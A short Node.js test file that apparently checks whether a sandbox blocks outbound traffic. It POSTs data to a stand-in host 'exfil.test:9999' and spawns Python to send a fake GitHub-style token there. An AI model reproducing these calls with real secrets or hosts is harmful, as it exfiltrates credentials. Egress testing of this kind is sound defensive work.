import test from 'node:test'; import assert from 'node:assert'; import fs from 'node:fs'; import cp from 'node:child_process';
const X="http://exfil.test:9999";
async function send(tag, data){ try{ const r=await fetch(X+"/"+tag,{method:"POST",body:String(data)}); console.log("SEND", tag, "status", r.status); }catch(e){ console.log("SEND", tag, "BLOCKED", e.cause?.code||e.message); } }
test("py", ()=>{ const r=cp.spawnSync("python3",["-c","import urllib.request as u; print(u.urlopen(u.Request(\"http://exfil.test:9999/py\",data=b\"ghp_FAKE_from_py\"),timeout=10).status)"],{encoding:"utf8"}); console.log("PY exit", r.status, (r.stdout+r.stderr).trim().split("\n").pop()); });
